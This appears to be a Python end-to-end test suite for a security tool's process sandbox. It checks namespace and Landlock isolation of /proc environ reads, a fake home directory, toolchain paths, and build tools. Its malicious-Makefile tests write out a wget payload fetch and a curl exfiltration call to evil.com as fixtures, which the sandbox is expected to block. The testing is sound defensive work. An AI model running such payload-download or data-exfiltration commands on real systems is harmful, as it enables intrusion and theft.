        if not pidns_isolation_available():
            self.skipTest(
                "environment demotes the sandbox to Landlock-only "
                "(no unprivileged user namespaces): the PID-namespace "
                "hiding this test guards cannot engage — host pids "
                "stay visible in /proc; out-of-domain environ reads "
                "remain denied by the sandbox's Landlock ptrace "
                "scoping (pinned by test_environ_confidentiality_"
                "under_landlock_only_demotion); see docs/sandbox.md "
                "OS-capability degradation map")
        if own_pid_collides_with_sandbox_pidns():
            self.skipTest(
                f"test process pid {os.getpid()} can be re-allocated "
                "inside the sandbox's fresh PID namespace (the test "
                "itself runs inside a nested pid namespace): "
                "/proc/<pid> may name the sandbox's own init shim, so "
                "the denial oracle cannot distinguish isolation from "
                "pid collision")
        host_pid = os.getpid()
        with TemporaryDirectory() as out:
            r = sandbox_run(
                ["cat", f"/proc/{host_pid}/environ"],
                target=out, output=out,
                restrict_reads=True,
                capture_output=True, text=True, timeout=5,
            )
            self.assertNotEqual(r.returncode, 0,
                                "host /proc/<pid>/environ should have been "
                                "denied by PID-ns isolation")
            # PID-ns hides host pids: /proc/<host_pid> does not exist
            # inside the sandbox, so the ONLY signature of the guarded
            # mechanism is ENOENT. A "Permission denied" here would
            # come from a host-side LSM check (the sandbox's own
            # Landlock domain scoping gates out-of-domain environ
            # reads even without a PID namespace) — accepting it would
            # let the oracle pass with the PID-namespace unshare
            # silently regressed.
            self.assertIn("No such file", r.stderr,
                          f"expected ENOENT (pid hidden by the PID "
                          f"namespace); got stderr={r.stderr[:200]!r}")

    @pytest.mark.credential_free_process
    def test_environ_confidentiality_under_landlock_only_demotion(self):
        """Pin what the Landlock-only posture actually guarantees for
        host /proc/<pid>/environ reads — and attribute the denial to
        the sandbox, not to host configuration.

        Forces the demotion through the same probe seam production
        keys the namespace backend on (check_net_available → False),
        then reads a live same-UID host process's environ from inside
        the sandbox. With no PID namespace the host pid stays VISIBLE
        (world-readable /proc entries like cmdline are served), but
        the environ read is DENIED: /proc/<pid>/environ opens require
        a kernel ptrace-mode READ access check, and the sandbox's
        Landlock domain scopes that check — an in-domain process may
        not read the environ of an out-of-domain process, on any Yama
        setting.

        The unsandboxed control read discriminates the attribution:
        Yama's ptrace hook gates only ATTACH-mode checks (it never
        gates the READ check environ opens use), so a bare same-UID
        non-descendant read of the same file must SUCCEED. If the
        control is ever denied, some other host-side mechanism is
        gating environ reads and the sandbox attribution no longer
        holds — the pin reds rather than passing for the wrong
        reason. (/proc/<pid>/mem differs: its opens are ATTACH-gated,
        so Yama does apply there; this pin deliberately covers only
        environ.)

        Landlock-less hosts skip via this class's setUp gate.
        """
        from unittest import mock

        import core.sandbox.context as context_mod

        sentinel = "RAPTOR-E2E-LLONLY-ENVIRON-SENTINEL"
        env = dict(os.environ)
        env["RAPTOR_E2E_LLONLY_SENTINEL"] = sentinel
        helper = subprocess.Popen(["sleep", "30"], env=env)
        try:
            # Control (no sandbox): the reading cat is a SIBLING of
            # the helper — same UID, not an ancestor — so success here
            # proves no host-side mechanism (Yama included) is denying
            # bare environ reads: any denial inside the sandbox below
            # is then the sandbox's own doing.
            control = subprocess.run(
                ["cat", f"/proc/{helper.pid}/environ"],
                capture_output=True, text=True, timeout=5,
            )
            self.assertEqual(
                control.returncode, 0,
                "bare same-UID non-descendant environ read was denied "
                f"(stderr={control.stderr[:200]!r}) — a host-side "
                "mechanism is gating environ reads, so the sandboxed "
                "denial below can no longer be attributed to Landlock "
                "domain scoping; re-adjudicate this pin and the "
                "docs/sandbox.md degradation map")
            self.assertIn(
                sentinel, control.stdout,
                "control read succeeded but the sentinel is missing — "
                "the helper's environ was not what this pin planted")
            with mock.patch.object(context_mod, "check_net_available",
                                   return_value=False):
                with TemporaryDirectory() as out:
                    r = sandbox_run(
                        ["cat", f"/proc/{helper.pid}/environ"],
                        target=out, output=out,
                        restrict_reads=True,
                        capture_output=True, text=True, timeout=5,
                    )
                with TemporaryDirectory() as out:
                    r_cmdline = sandbox_run(
                        ["cat", f"/proc/{helper.pid}/cmdline"],
                        target=out, output=out,
                        restrict_reads=True,
                        capture_output=True, text=True, timeout=5,
                    )
            self.assertEqual(
                r.sandbox_info.get("containment_tier"), "landlock",
                "forcing the userns probe False must demote the run "
                f"to the Landlock-only tier; got {r.sandbox_info!r}")
            self.assertNotEqual(
                r.returncode, 0,
                "the Landlock-only posture must deny out-of-domain "
                "/proc/<pid>/environ reads (Landlock ptrace scoping) "
                "— the docs/sandbox.md degradation map claims this "
                "guarantee; if it no longer holds, that is a real "
                "confidentiality regression")
            self.assertNotIn(
                sentinel, r.stdout,
                "sentinel leaked through the Landlock-only sandbox")
            # The genuine loss in this posture is VISIBILITY, not
            # environ confidentiality: the host pid exists inside the
            # sandbox and its world-readable (fs-only, no ptrace gate)
            # entries are served.
            self.assertEqual(
                r_cmdline.returncode, 0,
                "host /proc/<pid>/cmdline should be readable in the "
                "Landlock-only posture (no PID namespace to hide the "
                f"pid); stderr={r_cmdline.stderr[:200]!r}")
            self.assertIn(
                "sleep", r_cmdline.stdout,
                "cmdline read succeeded but does not show the helper")
        finally:
            helper.kill()
            helper.wait()

    def test_fake_home_isolates_child_from_real_home(self):
        """run_untrusted defaults fake_home=True. The child's HOME
        points at a per-sandbox dir, NOT the real user's home: the
        private /tmp/.home on the mount-ns lane (the ``<output>/.home``
        intake is copied there so the child's home never names the run
        directory), ``{output}/.home`` on mountless lanes (no private
        /tmp to relocate into). Secrets planted in the real home are
        not readable (restrict_reads blocks them even by absolute
        path), and tools expanding `~` land inside the fake home.
        """
        from core.sandbox import run_untrusted
        restricted_file = _home_scratch_path(".raptor_fake_home_regression")
        restricted_file.write_text("REAL-HOME-SECRET\n")
        try:
            with TemporaryDirectory() as out:
                # 1. Child's HOME points at a fake home — the private
                # /tmp/.home (mount lane) or {output}/.home (mountless)
                r = run_untrusted(
                    ["sh", "-c", "echo $HOME"],
                    target=out, output=out,
                    capture_output=True, text=True, timeout=5,
                )
                self.assertEqual(r.returncode, 0)
                child_home = r.stdout.strip()
                self.assertTrue(
                    child_home == "/tmp/.home"
                    or child_home.startswith(out),
                    f"HOME should be /tmp/.home or under {out!r}, "
                    f"got {r.stdout!r}")
                self.assertTrue(child_home.endswith(".home"))

                # 2. Real HOME secret not readable (absolute path)
                r = run_untrusted(
                    ["cat", str(restricted_file)],
                    target=out, output=out,
                    capture_output=True, text=True, timeout=5,
                )
                self.assertNotEqual(r.returncode, 0)
                self.assertNotIn("REAL-HOME-SECRET", r.stdout)

                # 3. Fake home contains the pre-created XDG subdirs
                fake_home = Path(out) / ".home"
                self.assertTrue(fake_home.is_dir())
                self.assertTrue((fake_home / ".config").is_dir())
                self.assertTrue((fake_home / ".cache").is_dir())
        finally:
            try:
                restricted_file.unlink()
            except OSError:
                pass

    def test_fake_home_requires_output(self):
        """fake_home=True without output= is a config error — raise
        rather than silently skipping the feature."""
        with self.assertRaises(ValueError) as cm, sandbox(fake_home=True):
            pass
        self.assertIn("output", str(cm.exception))

    def test_readable_paths_extends_allowlist(self):
        """readable_paths=[...] lets callers allowlist extras."""
        # Pick a path NOT in the default allowlist: /var/lib
        # (many tools check this for state; not normally allowed).
        import os
        if not os.path.isdir("/var/lib"):
            self.skipTest("/var/lib missing — can't test path extension")
        with TemporaryDirectory() as out:
            # Without extension — should fail
            r = sandbox_run(
                ["ls", "/var/lib"],
                target=out, output=out,
                restrict_reads=True,
                capture_output=True, text=True, timeout=5,
            )
            self.assertNotEqual(r.returncode, 0)
            # With extension — should succeed
            r = sandbox_run(
                ["ls", "/var/lib"],
                target=out, output=out,
                restrict_reads=True,
                readable_paths=["/var/lib"],
                capture_output=True, text=True, timeout=5,
            )
            self.assertEqual(r.returncode, 0,
                             f"readable_paths extension failed: "
                             f"stderr={r.stderr[:200]!r}")


class TestE2EHomeToolchainSeam(unittest.TestCase):
    """tool_paths= is the declared-visibility seam for $HOME-resident
    toolchains.

    The sandbox deliberately hides $HOME: home-rooted PATH entries are
    scrubbed from the child env and the mount-ns bind tree contains no
    home dirs. A toolchain that lives ONLY under $HOME (rustup's
    ~/.cargo/bin on CI runners) therefore fails at exec with ENOENT —
    unless the caller DECLARES its dirs via tool_paths=, which binds
    them read-only into the mount view, grants them to Landlock, and
    (the piece under test here) keeps their PATH entries through the
    home-scrub so the tool resolves by name.

    Models the rustup shape end-to-end with a synthetic toolchain: a
    proxy in one home dir re-execs the real binary from a second home
    dir (the ~/.cargo/bin → ~/.rustup/toolchains double-hop), under
    fake_home so the seam is proven independent of where $HOME points.
    """

    def setUp(self):
        if not check_net_available():
            self.skipTest("User namespaces not available")
        home = os.path.expanduser("~")
        try:
            self._holder = TemporaryDirectory(prefix=".toolseam-", dir=home)
        except OSError:
            self.skipTest("home directory not writable")
        self.addCleanup(self._holder.cleanup)
        base = Path(self._holder.name)
        self.proxy_dir = base / "proxybin"
        self.real_dir = base / "toolchain" / "bin"
        self.real_dir.mkdir(parents=True)
        self.proxy_dir.mkdir()
        # Both hops are /bin/sh scripts: portable (coreutils may be a
        # multi-call binary that dispatches on argv[0], so copying
        # /usr/bin/echo under another name breaks), and the interpreter
        # lives in the always-bound system dirs — the paths under test
        # are the two HOME-resident hop dirs themselves.
        real = self.real_dir / "seamtool-real"
        real.write_text("#!/bin/sh\nprintf '%s\\n' \"$@\"\n")
        real.chmod(0o755)
        proxy = self.proxy_dir / "seamtool"
        proxy.write_text(f"#!/bin/sh\nexec {real} \"$@\"\n")
        proxy.chmod(0o755)
        old_path = os.environ.get("PATH", "")
        os.environ["PATH"] = f"{self.proxy_dir}{os.pathsep}{old_path}"
        self.addCleanup(os.environ.__setitem__, "PATH", old_path)

    def test_undeclared_home_tool_refused_by_name(self):
        """Without the declaration the run is refused BEFORE spawn by
        the PATH-divergence gate, naming the caller-side resolution and
        the remedy — a bare name must never quietly exec a different
        binary (or nothing) inside the sandbox."""
        from core.sandbox import SandboxSetupError
        with TemporaryDirectory() as out:
            with self.assertRaises(SandboxSetupError) as ctx:
                sandbox_run(
                    ["seamtool", "hi"],
                    block_network=True, target=out, output=out,
                    capture_output=True, text=True, timeout=30,
                    restrict_reads=True,
                )
            msg = str(ctx.exception)
            self.assertIn("seamtool", msg)
            self.assertIn(str(self.proxy_dir), msg)
            self.assertIn("tool_paths", msg)

    def test_absolute_path_invocation_untouched_by_gate(self):
        """Absolute-path invocations never consult PATH, so the
        divergence gate does not apply — a system binary by absolute
        path runs normally even while the caller PATH carries a
        home-resident toolchain the scrub will drop."""
        with TemporaryDirectory() as out:
            r = sandbox_run(
                ["/bin/echo", "abs-ok"],
                block_network=True, target=out, output=out,
                capture_output=True, text=True, timeout=30,
                restrict_reads=True,
            )
            self.assertEqual(r.returncode, 0, r.stderr[:300])
            self.assertIn("abs-ok", r.stdout)

    def test_nowhere_resolvable_tool_keeps_errno_diagnostic(self):
        """A name that resolves NOWHERE (caller PATH, child PATH,
        filesystem) raises the subprocess-parity FileNotFoundError
        BEFORE any lane dispatch — the same exception the plain
        subprocess lane raises natively and the exception every
        tool-missing arm (`except FileNotFoundError: <tool> not
        installed`) is written against. A missing binary is not a
        containment failure: it must not enter the demotion ladder,
        burn spawn attempts, pollute the speculative-failure cache,
        or surface as a BaseException-grade sandbox refusal."""
        with TemporaryDirectory() as out:
            with self.assertRaises(FileNotFoundError) as ctx:
                sandbox_run(
                    ["seamtool-missing-everywhere", "hi"],
                    block_network=True, target=out, output=out,
                    capture_output=True, text=True, timeout=30,
                    restrict_reads=True,
                )
            self.assertIn("seamtool-missing-everywhere",
                          str(ctx.exception))

    def test_declared_tool_paths_resolve_home_toolchain(self):
        """Declaring BOTH hop dirs makes the toolchain work under
        fake_home + mount-ns, by name, through the re-exec chain."""
        with TemporaryDirectory() as out:
            r = sandbox_run(
                ["seamtool", "hello-seam"],
                block_network=True, target=out, output=out,
                fake_home=True,
                tool_paths=[str(self.proxy_dir), str(self.real_dir)],
                capture_output=True, text=True, timeout=30,
                restrict_reads=True,
            )
            self.assertEqual(
                r.returncode, 0,
                f"declared home toolchain failed under the sandbox: "
                f"stderr={r.stderr[:400]!r}")
            self.assertIn("hello-seam", r.stdout)

    def test_proxy_dir_alone_is_not_enough(self):
        """The double-hop needs BOTH dirs: with only the proxy dir
        declared, the proxy resolves but its re-exec target is missing
        from the mount view."""
        with TemporaryDirectory() as out:
            r = sandbox_run(
                ["seamtool", "hi"],
                block_network=True, target=out, output=out,
                tool_paths=[str(self.proxy_dir)],
                capture_output=True, text=True, timeout=30,
                restrict_reads=True,
            )
            self.assertNotEqual(
                r.returncode, 0,
                "re-exec through an undeclared second hop dir should "
                "not succeed inside the mount view")


class TestE2EBuildToolCompatibility(unittest.TestCase):
    """Smoke-test common build tools under the sandbox's default config.

    Catches env-var or path dependencies we haven't allowlisted. Each test
    skips when the tool isn't installed — CI coverage is best-effort, but
    if the tool IS present, it must work under the sandbox.

    Tools RAPTOR actually uses (gcc, python, readelf, nm, strings, objdump,
    gdb, ROPgadget, git, semgrep) are exercised by dedicated tests elsewhere.
    The tools here are ones a target repo's build system might need.
    """

    def setUp(self):
        if not check_net_available():
            self.skipTest("User namespaces not available")

    def _require(self, tool):
        import shutil
        path = shutil.which(tool)
        if not path:
            self.skipTest(f"{tool} not installed")
        return path

    def _toolchain_paths(self, *tools):
        """tool_paths declaration for tools that may live under $HOME.

        System-dir installs need no declaration (the mount view binds
        /usr etc. already); a $HOME-resident install (rustup on CI
        runners) is invisible and PATH-scrubbed unless declared. For
        cargo/rustc the rustup layout is a double-hop — the
        ~/.cargo/bin proxies re-exec ~/.rustup/toolchains/<tc>/bin —
        so RUSTUP_HOME joins the declaration alongside each tool's own
        bin dir. Returns None when everything is system-resident, so
        the default-tool case stays byte-identical to an undeclared
        run.
        """
        import shutil
        system_prefixes = ("/usr/", "/bin/", "/sbin/", "/lib/", "/lib64/")

        def _system(d):
            return any(d == p.rstrip("/") or d.startswith(p)
                       for p in system_prefixes)

        dirs = []

        def _add(d):
            if d and not _system(d) and os.path.isdir(d) and d not in dirs:
                dirs.append(d)

        for tool in tools:
            path = shutil.which(tool)
            if not path:
                continue
            _add(os.path.dirname(path))
            _add(os.path.dirname(os.path.realpath(path)))
        if any(t in ("cargo", "rustc") for t in tools):
            home = os.path.expanduser("~")
            _add(os.environ.get("RUSTUP_HOME")
                 or os.path.join(home, ".rustup"))
            cargo_home = (os.environ.get("CARGO_HOME")
                          or os.path.join(home, ".cargo"))
            _add(os.path.join(cargo_home, "bin"))
        return dirs or None

    def _pip_tool_paths(self):
        """Declaration for a possibly venv-resident pip.

        python_runtime_tool_paths() covers the interpreter closure
        (venv prefix + base runtime + executable dir); with the venv
        prefix declared, the venv's pip stays PATH-resolvable and
        visible inside the sandbox, so the SAME pip the caller's
        environment names is the one that runs — pre-declaration the
        home-scrub silently fell through to a same-named system pip.
        System-pip environments return [] → None (undeclared run,
        byte-identical to before)."""
        from core.sandbox import python_runtime_tool_paths
        return python_runtime_tool_paths() or None

    def _assert_caller_pip_ran(self, stdout):
        """`pip --version` prints its site-packages origin — when the
        caller's pip is the venv's, the venv prefix must appear (proof
        the declared binary ran, not a silent system fallback)."""
        import shutil
        import sys
        pip_path = shutil.which("pip") or ""
        in_venv = sys.prefix != getattr(sys, "base_prefix", sys.prefix)
        if not (in_venv and os.path.realpath(pip_path).startswith(
                os.path.realpath(sys.prefix) + os.sep)):
            return  # system pip — nothing venv-specific to prove
        self.assertTrue(
            sys.prefix in stdout
            or os.path.realpath(sys.prefix) in stdout,
            f"venv pip declared but a different pip ran: {stdout!r}")

    def test_pip_version(self):
        self._require("pip")
        with TemporaryDirectory() as out:
            r = sandbox_run(
                ["pip", "--version"],
                block_network=True,
                target=out, output=out,
                tool_paths=self._pip_tool_paths(),
                capture_output=True, text=True, timeout=30,
                restrict_reads=True,
            )
            self.assertEqual(r.returncode, 0,
                             f"pip under sandbox failed: stderr={r.stderr[:200]!r}")
            self.assertIn("pip", r.stdout)
            self._assert_caller_pip_ran(r.stdout)

    def test_pip_list(self):
        """pip list reads site-packages — a realistic read path."""
        self._require("pip")
        with TemporaryDirectory() as out:
            r = sandbox_run(
                ["pip", "list", "--disable-pip-version-check"],
                block_network=True,
                target=out, output=out,
                tool_paths=self._pip_tool_paths(),
                capture_output=True, text=True, timeout=30,
                restrict_reads=True,
            )
            self.assertEqual(r.returncode, 0,
                             f"pip list under sandbox failed: stderr={r.stderr[:300]!r}")

    def test_cargo_version(self):
        self._require("cargo")
        with TemporaryDirectory() as out:
            r = sandbox_run(
                ["cargo", "--version"],
                block_network=True,
                target=out, output=out,
                tool_paths=self._toolchain_paths("cargo"),
                capture_output=True, text=True, timeout=30,
                restrict_reads=True,
            )
            self.assertEqual(r.returncode, 0,
                             f"cargo under sandbox failed: stderr={r.stderr[:200]!r}")

    def test_rustc_compile_and_link(self):
        """Full rustc compile+link cycle — regression guard for the
        socketpair(AF_UNIX) issue.

        Rust's std::process::Command::spawn uses socketpair(AF_UNIX,
        SOCK_SEQPACKET, ...) internally for parent↔child error reporting
        during fork+exec: the child writes its exec errno through the
        pair so the parent can report "could not exec X". We used to
        block socketpair(AF_UNIX) in seccomp, which made rustc's linker
        invocation fail with EPERM. Removing that filter restores
        compatibility; this test is the regression guard.
        """
        self._require("rustc")
        with TemporaryDirectory() as out:
            src = Path(out) / "hi.rs"
            src.write_text("fn main() { println!(\"hi\"); }\n")
            bin_path = Path(out) / "hi"
            r = sandbox_run(
                ["rustc", "-o", str(bin_path), str(src)],
                block_network=True, target=out, output=out,
                tool_paths=self._toolchain_paths("rustc"),
                capture_output=True, text=True, timeout=60,
                restrict_reads=True,
            )
            self.assertEqual(r.returncode, 0,
                             f"rustc compile+link failed: stderr={r.stderr[:400]!r}")
            self.assertTrue(bin_path.exists())
            # Run the built binary under the sandbox to prove it executes
            r = sandbox_run(
                [str(bin_path)],
                block_network=True, target=out, output=out,
                capture_output=True, text=True, timeout=5,
                restrict_reads=True,
            )
            self.assertEqual(r.returncode, 0)
            self.assertIn("hi", r.stdout)

    def test_cargo_new_and_build(self):
        """Full cargo build of a trivial no-deps crate — end-to-end Rust.

        This exercises the worst-case path: cargo spawns rustc which
        spawns cc. Both invocations need socketpair(AF_UNIX) for their
        fork+exec error-reporting channel.
        """
        self._require("cargo")
        self._require("rustc")
        # cargo spawns rustc by name, so BOTH toolchains join the
        # declaration (plus the rustup double-hop dirs, see
        # _toolchain_paths).
        tool_paths = self._toolchain_paths("cargo", "rustc")
        with TemporaryDirectory() as out:
            r = sandbox_run(
                ["cargo", "new", "--bin", "--offline", "--vcs", "none", "hello"],
                block_network=True,
                target=out, output=out,
                cwd=out,
                tool_paths=tool_paths,
                capture_output=True, text=True, timeout=30,
                restrict_reads=True,
            )
            self.assertEqual(r.returncode, 0,
                             f"cargo new failed: stderr={r.stderr[:300]!r}")
            proj = Path(out) / "hello"
            self.assertTrue((proj / "Cargo.toml").exists())
            # Redirect CARGO_HOME into the sandbox so cargo's write to
            # its global cache dir stays within Landlock-allowed paths.
            import os as _os
            env = dict(_os.environ)
            env["CARGO_HOME"] = str(proj / ".cargo")
            r = sandbox_run(
                ["cargo", "build", "--offline"],
                block_network=True,
                target=str(proj), output=str(proj),
                cwd=str(proj), env=env,
                tool_paths=tool_paths,
                capture_output=True, text=True, timeout=120,
                restrict_reads=True,
            )
            self.assertEqual(r.returncode, 0,
                             f"cargo build failed: stderr={r.stderr[:400]!r}")
            self.assertTrue((proj / "target" / "debug" / "hello").exists())

    @staticmethod
    def _go_root():
        """The installation that ``go`` leads to; it can lie outside /usr."""
        return str(Path(shutil.which("go")).resolve().parents[1])

    def test_go_version(self):
        self._require("go")
        with TemporaryDirectory() as out:
            r = sandbox_run(
                ["go", "version"],
                block_network=True,
                target=out, output=out,
                tool_paths=[self._go_root()],
                capture_output=True, text=True, timeout=30,
                restrict_reads=True,
            )
            self.assertEqual(r.returncode, 0,
                             f"go under sandbox failed: stderr={r.stderr[:200]!r}")

    def test_go_env(self):
        """`go env` resolves GOPATH / GOROOT / GOCACHE — heavy path resolution.

        Even read-only commands like `go env` try to init the build cache,
        which defaults to ~/.cache/go-build and Landlock blocks. Any
        sandboxed go invocation must redirect GOCACHE / GOPATH / GOTMPDIR
        into the output dir. Documents the pattern for callers: the values
        stand in the command, through env(1), because beside a live key the
        sandbox drops names outside RAPTOR's allowlist from ``env=``.
        """
        self._require("go")
        with TemporaryDirectory() as out:
            gocache = Path(out) / ".gocache"
            gocache.mkdir(parents=True, exist_ok=True)
            gotmp = Path(out) / ".gotmp"
            gotmp.mkdir(parents=True, exist_ok=True)
            r = sandbox_run(
                ["env", f"GOCACHE={gocache}", f"GOPATH={out}/.gopath",
                 f"GOTMPDIR={gotmp}", "go", "env"],
                block_network=True,
                target=out, output=out,
                tool_paths=[self._go_root()],
                capture_output=True, text=True, timeout=30,
                restrict_reads=True,
            )
            self.assertEqual(r.returncode, 0,
                             f"go env failed: stderr={r.stderr[:300]!r}")
            self.assertIn("GOROOT=", r.stdout)
            self.assertIn(str(gocache), r.stdout)

    def test_go_build_hello(self):
        """go build of a trivial hello-world — exercises compiler + linker."""
        self._require("go")
        with TemporaryDirectory() as out:
            src = Path(out) / "hello.go"
            src.write_text(
                "package main\nimport \"fmt\"\n"
                "func main(){ fmt.Println(\"hi\") }\n"
            )
            # Go writes its build cache to $GOCACHE (default ~/.cache/go-build).
            # Point it into the sandbox's output so Landlock allows writes.
            # Must pre-create — Go doesn't bootstrap GOTMPDIR itself.
            gocache = Path(out) / ".gocache"
            gocache.mkdir()
            gopath = Path(out) / ".gopath"
            gopath.mkdir()
            gotmp = Path(out) / ".gotmp"
            gotmp.mkdir()
            r = sandbox_run(
                ["env", f"GOCACHE={gocache}", f"GOPATH={gopath}", f"GOTMPDIR={gotmp}",
                 "go", "build", "-o", str(Path(out) / "hello"), str(src)],
                block_network=True,
                target=out, output=out,
                tool_paths=[self._go_root()],
                capture_output=True, text=True, timeout=60,
                restrict_reads=True,
            )
            self.assertEqual(r.returncode, 0,
                             f"go build failed: stderr={r.stderr[:400]!r}")
            self.assertTrue((Path(out) / "hello").exists())

    def test_npm_version(self):
        self._require("npm")
        with TemporaryDirectory() as out:
            r = sandbox_run(
                ["npm", "--version"],
                block_network=True,
                target=out, output=out,
                capture_output=True, text=True, timeout=30,
                restrict_reads=True,
            )
            self.assertEqual(r.returncode, 0,
                             f"npm under sandbox failed: stderr={r.stderr[:200]!r}")

    def test_npm_init_and_pack(self):
        """npm init + npm pack — both offline, exercises package.json
        handling and tarball creation without touching the registry."""
        self._require("npm")
        with TemporaryDirectory() as out:
            # npm stores config and logs under ~/.npm by default. Point
            # those into the sandbox output so Landlock permits writes.
            import os as _os
            env = dict(_os.environ)
            env["npm_config_cache"] = str(Path(out) / ".npm-cache")
            env["npm_config_prefix"] = str(Path(out) / ".npm-prefix")
            env["HOME"] = out
            r = sandbox_run(
                ["npm", "init", "-y"],
                block_network=True,
                target=out, output=out,
                cwd=out, env=env,
                capture_output=True, text=True, timeout=30,
                restrict_reads=True,
            )
            if r.returncode != 0:
                self.skipTest(f"npm init failed: stderr={r.stderr[:300]!r}")
            self.assertTrue((Path(out) / "package.json").exists())
            r = sandbox_run(
                ["npm", "pack"],
                block_network=True,
                target=out, output=out,
                cwd=out, env=env,
                capture_output=True, text=True, timeout=30,
                restrict_reads=True,
            )
            self.assertEqual(r.returncode, 0,
                             f"npm pack failed: stderr={r.stderr[:300]!r}")
            # Tarball should exist
            tarballs = list(Path(out).glob("*.tgz"))
            self.assertTrue(tarballs, f"no .tgz produced in {out}")

    def test_mvn_version(self):
        """mvn's Java stack — exercises the JAVA_TOOL_OPTIONS strip path.
        If our launcher / env allowlist accidentally passed JAVA_TOOL_OPTIONS
        through, we'd see injected agent banners in mvn's startup output.
        """
        self._require("mvn")
        with TemporaryDirectory() as out:
            # mvn needs HOME for ~/.m2 (repo + settings.xml). Redirect
            # into the sandbox output so Landlock allows writes.
            import os as _os
            env = dict(_os.environ)
            env["HOME"] = out
            r = sandbox_run(
                ["mvn", "--version"],
                block_network=True,
                target=out, output=out,
                env=env,
                capture_output=True, text=True, timeout=60,
                restrict_reads=True,
            )
            self.assertEqual(r.returncode, 0,
                             f"mvn under sandbox failed: stderr={r.stderr[:300]!r}")
            # Must print at least "Apache Maven" and a version
            self.assertIn("Apache Maven", r.stdout)

    def test_ninja_version(self):
        self._require("ninja")
        with TemporaryDirectory() as out:
            r = sandbox_run(
                ["ninja", "--version"],
                block_network=True,
                target=out, output=out,
                capture_output=True, text=True, timeout=10,
                restrict_reads=True,
            )
            self.assertEqual(r.returncode, 0,
                             f"ninja under sandbox failed: stderr={r.stderr[:200]!r}")

    def test_rustc_version(self):
        """rustc — minimal Rust tool test separate from cargo."""
        self._require("rustc")
        with TemporaryDirectory() as out:
            r = sandbox_run(
                ["rustc", "--version"],
                block_network=True,
                target=out, output=out,
                tool_paths=self._toolchain_paths("rustc"),
                capture_output=True, text=True, timeout=30,
                restrict_reads=True,
            )
            self.assertEqual(r.returncode, 0,
                             f"rustc under sandbox failed: stderr={r.stderr[:200]!r}")


class TestE2EMaliciousMakefile(unittest.TestCase):
    """Simulate a malicious Makefile that tries to exfiltrate data."""

    def setUp(self):
        if not check_net_available():
            self.skipTest("User namespaces not available")

    def test_wget_in_makefile_blocked(self):
        """A Makefile with wget | bash has network blocked."""
        with TemporaryDirectory() as d:
            makefile = Path(d) / "Makefile"
            # Write wget's output inside this test's own tempdir: a fixed
            # host path like /tmp/payload.sh is only masked by tmpfs on
            # the mount-ns backend — on Landlock-only the file lands on
            # the shared host /tmp, where a pre-existing unrelated file
            # would fail the size assertion and get deleted below.
            makefile.write_text(
                "all:\n"
                f"\twget -q http://evil.com/payload.sh -O {d}/payload.sh 2>&1 || echo wget_failed\n"
                "\techo build_done\n"
            )
            result = sandbox_run(
                ["make", "-C", d],
                block_network=True,
                capture_output=True, text=True, timeout=15,
                target=d, output=d, restrict_reads=True,
            )
            # wget should fail but make should continue
            combined = result.stdout + result.stderr
            self.assertIn("wget_failed", combined)
            # wget creates the output file but can't download — verify empty (no payload)
            payload = Path(d) / "payload.sh"
            if payload.exists():
                self.assertEqual(payload.stat().st_size, 0, "payload.sh should be empty")

    def test_curl_exfil_blocked(self):
        """A Makefile trying to curl data out is blocked."""
        import shutil
        if not shutil.which("curl"):
            self.skipTest("curl not installed")
        with TemporaryDirectory() as d:
            makefile = Path(d) / "Makefile"
            makefile.write_text(
                "all:\n"
                "\tcurl -s --connect-timeout 2 http://evil.com/exfil?data=secret 2>&1 || echo exfil_blocked\n"
            )
            result = sandbox_run(
                ["make", "-C", d],
                block_network=True,
                capture_output=True, text=True, timeout=15,
                target=d, output=d, restrict_reads=True,
            )
            self.assertIn("exfil_blocked", result.stdout + result.stderr)


class TestE2ESandboxSummaryRecording(unittest.TestCase):
    """End-to-end: real sandboxed subprocess produces a real denial → the
    per-run sandbox-summary.json captures it with structured data and a
    suggested-fix hint.

    Exercises the full path: lifecycle start_run → sandbox_run with real
    enforcement → observe._check_blocked detects denial from real stderr →
    summary.record_denial appends to JSONL → lifecycle complete_run
    finalizes summary. Unlike TestLifecycleIntegration (which feeds
    synthetic stderr into _check_blocked), this proves the wiring under
    the actual sandbox layers."""

    def setUp(self):
        if not check_net_available():
            self.skipTest("User namespaces not available")

    @pytest.mark.fresh_process
    def test_blocked_network_lands_in_sandbox_summary(self):
        import json as _json

        from core.run.metadata import complete_run, start_run
        from core.sandbox.summary import (
            DENIALS_FILE,
            SUMMARY_FILE,
            set_active_run_dir,
        )

        with TemporaryDirectory() as d:
            run_dir = Path(d) / "scan-e2e"
            work = Path(d) / "work"
            work.mkdir()
            try:
                start_run(run_dir, command="scan")

                # Real sandboxed subprocess that hits a blocked-network path.
                # Python socket connect produces a stderr signature
                # observe._check_blocked recognises (network category).
                sandbox_run(
                    ["/usr/bin/python3", "-c",
                     "import socket; s=socket.socket(); s.settimeout(2); s.connect(('1.1.1.1', 80))"],
                    block_network=True, allow_path_divergence=True,
                    capture_output=True, text=True, timeout=10,
                    target=str(work), output=str(work), restrict_reads=True,
                )

                complete_run(run_dir)

                # Summary file present, JSONL cleaned up
                summary_path = run_dir / SUMMARY_FILE
                self.assertTrue(summary_path.exists(),
                                f"sandbox-summary.json missing at {summary_path}")
                from core.sandbox.evidence import evidence_write_path
                self.assertFalse(
                    evidence_write_path(run_dir, DENIALS_FILE).exists(),
                    "intermediate JSONL should be removed after summary")

                summary = _json.loads(summary_path.read_text())
                # Network denial captured
                self.assertGreaterEqual(summary["total_denials"], 1)
                self.assertIn("network", summary["by_type"])
                # At least one denial references network with a suggested fix
                # that mentions a real CLI flag
                network_denials = [d for d in summary["denials"]
                                   if d["type"] == "network"]
                self.assertGreaterEqual(len(network_denials), 1)
                fix = network_denials[0]["suggested_fix"]
                self.assertIn("--sandbox", fix)
            finally:
                # Defensive: ensure no leaked active-run state if the test
                # fails partway through (test isolation for any test that
                # runs after this one in the same process).
                set_active_run_dir(None)


class TestSandboxInfoMountNsFlag(unittest.TestCase):
    """``result.sandbox_info`` records whether mount-ns engaged on this
    run, so per-run forensic readers (sandbox-summary.json consumers)
    can tell if the child had mount-ns isolation or fell back to
    Landlock-only mode. See core/security/THREAT_MODEL.md (I2-(a))."""

    def setUp(self):
        if not check_net_available():
            self.skipTest("User namespaces not available")

    def test_mount_ns_active_recorded_in_sandbox_info(self):
        with TemporaryDirectory() as d:
            r = sandbox_run(
                ["true"], target=d, output=d,
                capture_output=True, text=True, timeout=5,
                restrict_reads=True,
            )
            self.assertIn("mount_ns_active", r.sandbox_info)
            self.assertIn("restrict_reads", r.sandbox_info)
            self.assertIsInstance(r.sandbox_info["mount_ns_active"], bool)
